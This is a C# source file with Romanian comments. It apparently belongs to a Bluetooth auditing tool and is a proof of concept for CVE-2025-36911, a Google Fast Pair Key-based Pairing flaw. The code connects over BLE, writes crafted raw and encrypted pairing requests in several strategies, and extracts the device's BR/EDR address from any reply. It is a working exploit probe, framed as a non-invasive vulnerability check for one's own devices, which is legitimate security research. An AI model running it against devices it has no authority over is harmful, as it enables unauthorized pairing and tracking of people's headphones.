using System;
using System.Collections.Generic;
using System.Globalization;
using System.IO;
using System.Linq;
using System.Runtime.InteropServices.WindowsRuntime;
using System.Security.Cryptography;
using System.Threading;
using System.Threading.Tasks;
using Windows.Devices.Bluetooth;
using Windows.Devices.Bluetooth.GenericAttributeProfile;

namespace BluetoothAuditor;

/// <summary>
/// Strategii de cerere Key-based Pairing (0xFE2C1234) testate de PoC-urile publice.
/// Varianta RAW nu conține cheia publică Anti-Spoofing, deci nu depinde de
/// baza de date Google (blocajul din planul inițial).
/// </summary>
public enum WhisperPairStrategy
{
    RawKbp,              // 0x00 0x11 | adresă | salt(8) - cea mai comună implementare vulnerabilă
    RawWithSeeker,       // 0x00 0x11 | adresă | adresă seeker(6) | salt(2)
    Retroactive,         // 0x00 0x0A | adresă | seeker(6) | salt(2)
    Extended,            // 0x00 0x10 | adresă | salt(8) - răspuns extins
    NoFlags,             // 0x00 0x00 | adresă | salt(8) - fără niciun flag
    InitiateBondingOnly, // 0x00 0x01 | adresă | salt(8) - doar bitul 0 (initiate bonding)
    EncryptedSpec        // protocol oficial: ECDH P-256 + AES-128-ECB cu cheia Anti-Spoofing
}

public sealed class WhisperPairResult
{
    public string TargetMac { get; set; } = string.Empty;
    public bool Connected { get; set; }
    public bool ServiceFound { get; set; }
    public bool WriteAccepted { get; set; }
    public bool ProviderReplied { get; set; }
    public bool IsVulnerable => ProviderReplied;
    public string? BrEdrAddressObserved { get; set; }
    public string? StrategyUsed { get; set; }
    public List<string> Notifications { get; } = new();
    public List<string> Attempts { get; } = new();
    public string Evidence { get; set; } = string.Empty;
}

/// <summary>
/// PoC **non-invaziv** pentru CVE-2025-36911: scrie o cerere Key-based Pairing
/// și așteaptă notificarea de răspuns. Nu face pairing BR/EDR, nu scrie Account
/// Key, nu declanșează sunet și nu întrerupe conexiunea curentă a utilizatorului.
///
/// Utilizare autorizată, doar pe dispozitive proprii.
/// </summary>
public static class KeyBasedPairingProber
{
    private const string FastPairServiceMarker = "fe2c";
    private const string KeyBasedPairingUuid = "fe2c1234";

    /// <summary>
    /// Construiește cererea de 16 octeți și secretul folosit la decriptarea
    /// răspunsului (salt-ul completat cu zerouri, conform PoC-urilor publice).
    /// </summary>
    public static (byte[] Request, byte[] SharedSecret) BuildRequest(
        WhisperPairStrategy strategy,
        string targetMac,
        string? seekerMac = null)
    {
        if (strategy == WhisperPairStrategy.EncryptedSpec)
        {
            throw new ArgumentException(
                "Strategia EncryptedSpec necesită cheia publică Anti-Spoofing; " +
                "folosește FastPairEncryptedPairing.BuildRequest.", nameof(strategy));
        }

        byte[] target = ParseMac(targetMac);

        byte flags = strategy switch
        {
            WhisperPairStrategy.RawKbp or WhisperPairStrategy.RawWithSeeker => 0x11,
            WhisperPairStrategy.Retroactive => 0x0A,
            WhisperPairStrategy.Extended => 0x10,
            WhisperPairStrategy.NoFlags => 0x00,
            WhisperPairStrategy.InitiateBondingOnly => 0x01,
            _ => throw new ArgumentOutOfRangeException(nameof(strategy))
        };

        byte[] request = new byte[16];
        request[0] = 0x00; // KEY_BASED_PAIRING_REQUEST
        request[1] = flags;
        Array.Copy(target, 0, request, 2, 6);

        if (strategy == WhisperPairStrategy.RawWithSeeker || strategy == WhisperPairStrategy.Retroactive)
        {
            byte[] seeker = string.IsNullOrWhiteSpace(seekerMac)
                ? new byte[6]
                : ParseMac(seekerMac);
            Array.Copy(seeker, 0, request, 8, 6);
            byte[] salt2 = RandomNumberGenerator.GetBytes(2);
            Array.Copy(salt2, 0, request, 14, 2);
            return (request, RandomNumberGenerator.GetBytes(16));
        }

        byte[] salt8 = RandomNumberGenerator.GetBytes(8);
        Array.Copy(salt8, 0, request, 8, 8);
        byte[] sharedSecret = new byte[16];
        Array.Copy(salt8, 0, sharedSecret, 0, 8);
        return (request, sharedSecret);
    }

    /// <summary>
    /// Extrage adresa BR/EDR din notificare: răspuns standard, răspuns extins,
    /// variantă criptată cu secretulPartajat sau pattern valid de MAC.
    /// </summary>
    public static string? ParseProviderAddress(byte[] data, byte[]? sharedSecret = null)
    {
        if (data == null || data.Length < 7)
            return null;

        if (data[0] == 0x01)
        {
            string? addr = FormatMac(data, 1);
            if (IsPlausibleMac(addr)) return addr;
        }

        if (data[0] == 0x02 && data.Length >= 9 && data[2] >= 1)
        {
            string? addr = FormatMac(data, 3);
            if (IsPlausibleMac(addr)) return addr;
        }

        if (sharedSecret != null && sharedSecret.Length == 16 && data.Length == 16)
        {
            try
            {
                byte[] plain = FastPairCrypto.DecryptBlock(sharedSecret, data);
                if (plain[0] == 0x01)
                {
                    string? addr = FormatMac(plain, 1);
                    if (IsPlausibleMac(addr)) return addr;
                }
            }
            catch (CryptographicException)
            {
                // Răspunsul nu e criptat cu acest secret; se continuă cu scanarea.
            }
        }

        for (int offset = 0; offset <= data.Length - 6; offset++)
        {
            string? addr = FormatMac(data, offset);
            if (IsPlausibleMac(addr)) return addr;
        }

        return null;
    }

    /// <summary>
    /// Rulează scenariul pe o țintă explicită. Nu verifică pairing mode-ul:
    /// exact asta este obiectul testului (CVE-2025-36911).
    /// </summary>
    public static async Task<WhisperPairResult> ExecuteAsync(
        BluetoothDeviceRecord record,
        int timeoutSeconds = 15,
        int maxRetries = 3,
        int responseTimeoutSeconds = 12,
        byte[]? providerPublicKey = null,
        int? modelId = null,
        bool encryptedOnly = false,
        CancellationToken ct = default)
    {
        var result = new WhisperPairResult { TargetMac = record.MacAddress };

        if (!ulong.TryParse(record.MacAddress, NumberStyles.HexNumber,
                CultureInfo.InvariantCulture, out ulong btAddress))
        {
            result.Evidence = "MAC invalid în înregistrare.";
            return result;
        }

        BluetoothAddressType addressType =
            string.Equals(record.Advertisement?.AddressKind, "Public", StringComparison.OrdinalIgnoreCase)
                ? BluetoothAddressType.Public
                : BluetoothAddressType.Random;

        Console.WriteLine($"  -> [WHISPER-POC] Conectare BLE la {record.MacAddress} ({addressType})...");

        BluetoothLEDevice? device = null;
        for (int attempt = 1; attempt <= maxRetries; attempt++)
        {
            ct.ThrowIfCancellationRequested();
            try
            {
                var connectTask = BluetoothLEDevice.FromBluetoothAddressAsync(btAddress, addressType).AsTask();
                var timeoutTask = Task.Delay(TimeSpan.FromSeconds(timeoutSeconds), ct);
                var finished = await Task.WhenAny(connectTask, timeoutTask);

                if (finished == timeoutTask)
                {
                    result.Attempts.Add($"conectare {attempt}/{maxRetries}: timeout {timeoutSeconds}s");
                    continue;
                }

                device = await connectTask;
                if (device != null)
                {
                    result.Connected = true;
                    result.Attempts.Add($"conectare {attempt}/{maxRetries}: OK");
                    break;
                }
            }
            catch (Exception ex)
            {
                result.Attempts.Add($"conectare {attempt}/{maxRetries}: {ex.Message}");
            }

            if (attempt < maxRetries)
                await Task.Delay(2000, ct);
        }

        if (device == null)
        {
            result.Evidence = "Conectarea GATT a eșuat; nu s-a putut testa Key-based Pairing.";
            foreach (string attempt in result.Attempts)
                Console.WriteLine($"  -> [WHISPER-POC] {attempt}");
            return result;
        }

        using (device)
        {
            GattDeviceServicesResult? services = null;
            for (int attempt = 1; attempt <= maxRetries; attempt++)
            {
                try
                {
                    services = await device.GetGattServicesAsync(BluetoothCacheMode.Uncached);
                    if (services.Status == GattCommunicationStatus.Success)
                        break;
                    result.Attempts.Add($"enumerare {attempt}/{maxRetries}: {services.Status}");
                }
                catch (Exception ex)
                {
                    result.Attempts.Add($"enumerare {attempt}/{maxRetries}: {ex.Message}");
                }
                if (attempt < maxRetries)
                    await Task.Delay(1500, ct);
            }

            if (services == null || services.Status != GattCommunicationStatus.Success)
            {
                result.Evidence = "Enumerarea serviciilor GATT a eșuat.";
                return result;
            }

            using var fastPairService = services.Services.FirstOrDefault(s =>
                s.Uuid.ToString().Contains(FastPairServiceMarker, StringComparison.OrdinalIgnoreCase));

            if (fastPairService == null)
            {
                result.Evidence = "Serviciul 0xFE2C nu e expus prin GATT; ținta nu e testabilă prin această metodă.";
                return result;
            }
            result.ServiceFound = true;

            var charsResult = await fastPairService.GetCharacteristicsAsync(BluetoothCacheMode.Uncached);
            if (charsResult.Status != GattCommunicationStatus.Success)
            {
                result.Evidence = $"Enumerarea caracteristicilor 0xFE2C a eșuat: {charsResult.Status}";
                return result;
            }

            Console.WriteLine("  -> [WHISPER-POC] Caracteristici 0xFE2C (diagnostic):");
            foreach (var ch in charsResult.Characteristics)
                Console.WriteLine($"     {ch.Uuid} | {ch.CharacteristicProperties}");

            // Rezolvă cheia publică Anti-Spoofing pentru protocolul criptat:
            // fie primită explicit, fie din catalogul celor 25 de modele, pe baza
            // Model ID-ului citit din caracteristica FE2C1233.
            if (providerPublicKey == null)
            {
                // Prioritate: Model ID setat manual (--model-id), exact ca pasul
                // „Set Model ID” din UI-ul harness-ului. Căștile deja împerecheate
                // nu mai difuzează Model ID-ul de 3 octeți, iar FE2C1233 returnează
                // 0 octeți prin WinRT, deci citirea automată nu e folosibilă.
                if (modelId == null)
                {
                    modelId = await TryReadModelIdAsync(charsResult);
                }
                else
                {
                    Console.WriteLine($"  -> [WHISPER-POC] Model ID setat manual: 0x{modelId.Value:X6} ({modelId.Value}).");
                }

                if (modelId is int id)
                {
                    var model = FastPairCatalog.Find(LoadCatalog(), id);
                    if (model != null)
                    {
                        providerPublicKey = Convert.FromHexString(model.PublicKeyHex);
                        Console.WriteLine($"  -> [WHISPER-POC] Model ID 0x{id:X6} ({model.Name}, {model.Vendor}): cheie Anti-Spoofing găsită.");
                    }
                    else
                    {
                        Console.WriteLine($"  -> [WHISPER-POC] Model ID 0x{id:X6} nu e în catalog; rămâne doar modul RAW.");
                    }
                }
                else
                {
                    Console.WriteLine("  -> [WHISPER-POC] Model ID indisponibil; rămâne doar modul RAW.");
                }
            }

            var characteristic = charsResult.Characteristics.FirstOrDefault(c =>
                c.Uuid.ToString().Contains(KeyBasedPairingUuid, StringComparison.OrdinalIgnoreCase)) ??
                charsResult.Characteristics.FirstOrDefault(c =>
                    c.CharacteristicProperties.HasFlag(GattCharacteristicProperties.Write) ||
                    c.CharacteristicProperties.HasFlag(GattCharacteristicProperties.WriteWithoutResponse));

            if (characteristic == null)
            {
                result.Evidence = "Caracteristica Key-based Pairing (0xFE2C1234) nu e prezentă.";
                return result;
            }

            bool canWrite =
                characteristic.CharacteristicProperties.HasFlag(GattCharacteristicProperties.Write) ||
                characteristic.CharacteristicProperties.HasFlag(GattCharacteristicProperties.WriteWithoutResponse);

            if (!canWrite)
            {
                result.Evidence = $"Caracteristica {characteristic.Uuid} nu permite scriere " +
                                  $"({characteristic.CharacteristicProperties}).";
                return result;
            }

            // Abonează TOATE caracteristicile cu Notify/Indicate din 0xFE2C.
            // Răspunsul KBP ar trebui să vină pe 0xFE2C1234, dar diagnosticăm și
            // cazul în care firmware-ul trimite pe altă caracteristică.
            var notifyCharacteristics = charsResult.Characteristics.Where(c =>
                c.CharacteristicProperties.HasFlag(GattCharacteristicProperties.Notify) ||
                c.CharacteristicProperties.HasFlag(GattCharacteristicProperties.Indicate)).ToList();

            if (notifyCharacteristics.Count == 0)
            {
                result.Evidence = "Nicio caracteristică 0xFE2C nu suportă Notify/Indicate.";
                return result;
            }

            TaskCompletionSource<byte[]> pending =
                new(TaskCreationOptions.RunContinuationsAsynchronously);

            void OnValueChanged(GattCharacteristic sender, GattValueChangedEventArgs args)
            {
                try
                {
                    byte[] payload = args.CharacteristicValue.ToArray();
                    string hex = Convert.ToHexString(payload);
                    result.Notifications.Add($"{sender.Uuid}:{hex}");
                    Console.WriteLine($"  -> [WHISPER-POC] Notificare pe {sender.Uuid} ({payload.Length} octeți): {hex}");
                    pending.TrySetResult(payload);
                }
                catch (Exception ex)
                {
                    pending.TrySetException(ex);
                }
            }

            var subscribed = new List<GattCharacteristic>();
            try
            {
                foreach (var ch in notifyCharacteristics)
                {
                    var mode = ch.CharacteristicProperties.HasFlag(GattCharacteristicProperties.Notify)
                        ? GattClientCharacteristicConfigurationDescriptorValue.Notify
                        : GattClientCharacteristicConfigurationDescriptorValue.Indicate;

                    var cccd = await ch.WriteClientCharacteristicConfigurationDescriptorAsync(mode);
                    Console.WriteLine($"  -> [WHISPER-POC] CCCD {ch.Uuid} -> {mode}: {cccd}");

                    if (cccd == GattCommunicationStatus.Success)
                    {
                        ch.ValueChanged += OnValueChanged;
                        subscribed.Add(ch);
                    }
                }

                if (subscribed.Count == 0)
                {
                    result.Evidence = "Activarea Notify/Indicate a eșuat pe toate caracteristicile 0xFE2C.";
                    return result;
                }

                var strategies = new List<WhisperPairStrategy>();
                // Cererea conformă specificației are prioritate: dacă dispozitivul o
                // acceptă, nu mai pierdem timp cu variantele RAW, care oricum sunt ignorate
                // de un provider care validează criptarea.
                if (providerPublicKey != null)
                    strategies.Add(WhisperPairStrategy.EncryptedSpec);

                if (!encryptedOnly || providerPublicKey == null)
                {
                    strategies.AddRange(new[]
                    {
                        WhisperPairStrategy.RawKbp,
                        WhisperPairStrategy.Retroactive,
                        WhisperPairStrategy.Extended,
                        WhisperPairStrategy.NoFlags,
                        WhisperPairStrategy.InitiateBondingOnly,
                        WhisperPairStrategy.RawWithSeeker
                    });
                }

                foreach (var strategy in strategies)
                {
                    ct.ThrowIfCancellationRequested();
                    pending = new TaskCompletionSource<byte[]>(TaskCreationOptions.RunContinuationsAsynchronously);

                    byte[] request;
                    byte[] sharedSecret;
                    if (strategy == WhisperPairStrategy.EncryptedSpec)
                    {
                        var encrypted = FastPairEncryptedPairing.BuildRequest(
                            record.MacAddress, providerPublicKey!);
                        request = encrypted.Payload;
                        sharedSecret = encrypted.SessionKey;
                    }
                    else
                    {
                        (request, sharedSecret) = BuildRequest(strategy, record.MacAddress);
                    }
                    string hexRequest = Convert.ToHexString(request);
                    Console.WriteLine($"  -> [WHISPER-POC] {strategy}: scriere {hexRequest}");

                    GattCommunicationStatus writeStatus;
                    try
                    {
                        writeStatus = await characteristic.WriteValueAsync(
                            request.AsBuffer(), GattWriteOption.WriteWithResponse);

                        if (writeStatus != GattCommunicationStatus.Success)
                        {
                            result.Attempts.Add($"{strategy}: WithResponse refuzat ({writeStatus}); încerc WriteWithoutResponse");
                            writeStatus = await characteristic.WriteValueAsync(
                                request.AsBuffer(), GattWriteOption.WriteWithoutResponse);
                        }
                    }
                    catch (Exception ex)
                    {
                        string detail = string.IsNullOrWhiteSpace(ex.Message)
                            ? ex.GetType().Name
                            : $"{ex.GetType().Name}: {ex.Message}";
                        result.Attempts.Add($"{strategy}: excepție la scriere: {detail}");
                        continue;
                    }

                    if (writeStatus != GattCommunicationStatus.Success)
                    {
                        result.Attempts.Add($"{strategy}: scriere refuzată ({writeStatus})");
                        continue;
                    }

                    result.WriteAccepted = true;
                    result.Attempts.Add($"{strategy}: scriere acceptată");

                    // Harness-ul oficial lasă întregul atac să ruleze 25 s
                    // (toolkit-server/src/index.ts). Pentru cererea conformă
                    // specificației folosim aceeași fereastră; variantele RAW au
                    // arătat deja că nu primesc răspuns, deci așteptăm mai puțin.
                    int waitSeconds = strategy == WhisperPairStrategy.EncryptedSpec
                        ? Math.Max(responseTimeoutSeconds, 25)
                        : responseTimeoutSeconds;

                    var responseTask = await Task.WhenAny(
                        pending.Task,
                        Task.Delay(TimeSpan.FromSeconds(waitSeconds), ct));

                    if (responseTask != pending.Task)
                    {
                        result.Attempts.Add($"{strategy}: fără răspuns în {waitSeconds}s");
                        continue;
                    }

                    byte[] response = await pending.Task;
                    result.ProviderReplied = true;
                    result.StrategyUsed = strategy.ToString();
                    result.BrEdrAddressObserved = ParseProviderAddress(response, sharedSecret);
                    result.Evidence = string.IsNullOrEmpty(result.BrEdrAddressObserved)
                        ? $"Providerul a răspuns la {strategy}, dar adresa BR/EDR nu a putut fi extrasă."
                        : $"Providerul a răspuns la {strategy}; adresă BR/EDR: {result.BrEdrAddressObserved}.";
                    Console.WriteLine($"  -> [!] {result.Evidence}");
                    break;
                }

                if (!result.ProviderReplied)
                {
                    result.Evidence = result.WriteAccepted
                        ? "Scrierea a fost acceptată, dar Providerul nu a răspuns; nu declarăm vulnerabilitate."
                        : "Nicio strategie nu a fost acceptată la scriere; ținta pare să enforce-uiască regula.";
                }
            }
            finally
            {
                foreach (var ch in subscribed)
                    ch.ValueChanged -= OnValueChanged;
            }
        }

        foreach (string attempt in result.Attempts)
            Console.WriteLine($"  -> [WHISPER-POC] {attempt}");

        return result;
    }

    private static IReadOnlyList<FastPairCatalog.Model> LoadCatalog()
    {
        string path = Path.Combine(AppContext.BaseDirectory, "fastpair_models.json");
        return File.Exists(path) ? FastPairCatalog.Load(path) : Array.Empty<FastPairCatalog.Model>();
    }

    /// <summary>
    /// Citește Model ID-ul Fast Pair din caracteristica FE2C1233 și îl
    /// interpretează în ambele ordini de octeți, alegând varianta din catalog.
    /// </summary>
    private static async Task<int?> TryReadModelIdAsync(GattCharacteristicsResult charsResult)
    {
        var modelChar = charsResult.Characteristics.FirstOrDefault(c =>
            c.Uuid.ToString().Contains("fe2c1233", StringComparison.OrdinalIgnoreCase));
        if (modelChar == null)
        {
            Console.WriteLine("  -> [WHISPER-POC] FE2C1233 lipsește; nu pot citi Model ID-ul.");
            return null;
        }
        if (!modelChar.CharacteristicProperties.HasFlag(GattCharacteristicProperties.Read))
        {
            Console.WriteLine($"  -> [WHISPER-POC] FE2C1233 nu suportă Read ({modelChar.CharacteristicProperties}).");
            return null;
        }

        try
        {
            Console.WriteLine("  -> [WHISPER-POC] Citesc Model ID din FE2C1233...");
            var read = await modelChar.ReadValueAsync(BluetoothCacheMode.Uncached);
            if (read.Status != GattCommunicationStatus.Success || read.Value == null)
            {
                Console.WriteLine($"  -> [WHISPER-POC] Citirea FE2C1233 a eșuat: status={read.Status}, " +
                                  $"valoare={(read.Value == null ? "null" : "prezentă")}.");
                return null;
            }

            byte[] data = read.Value.ToArray();
            if (data.Length < 3)
            {
                Console.WriteLine($"  -> [WHISPER-POC] FE2C1233 a returnat {data.Length} octeți: " +
                                  $"{Convert.ToHexString(data)} — prea puțin pentru Model ID.");
                return null;
            }

            int little = data[0] | (data[1] << 8) | (data[2] << 16);
            int big = (data[0] << 16) | (data[1] << 8) | data[2];
            Console.WriteLine($"  -> [WHISPER-POC] Model ID din FE2C1233: {Convert.ToHexString(data)} " +
                              $"(LE=0x{little:X6}, BE=0x{big:X6})");

            var catalog = LoadCatalog();
            if (FastPairCatalog.Find(catalog, little) != null) return little;
            if (FastPairCatalog.Find(catalog, big) != null) return big;
            return little;
        }
        catch (Exception ex)
        {
            Console.WriteLine($"  -> [WHISPER-POC] Citirea Model ID a eșuat: {ex.Message}");
            return null;
        }
    }

    private static byte[] ParseMac(string mac)
    {
        string hex = new string(mac.Where(Uri.IsHexDigit).ToArray()).ToUpperInvariant();
        if (hex.Length != 12)
            throw new ArgumentException($"Adresa MAC trebuie să aibă 12 cifre hex: '{mac}'.", nameof(mac));
        return Convert.FromHexString(hex);
    }

    private static string? FormatMac(byte[] data, int offset)
    {
        if (offset < 0 || offset + 6 > data.Length)
            return null;
        return string.Join(":", data.Skip(offset).Take(6).Select(b => b.ToString("X2", CultureInfo.InvariantCulture)));
    }

    private static bool IsPlausibleMac(string? mac)
    {
        if (string.IsNullOrWhiteSpace(mac))
            return false;
        if (mac is "00:00:00:00:00:00" or "FF:FF:FF:FF:FF:FF")
            return false;
        return mac.Split(':').Length == 6;
    }
}
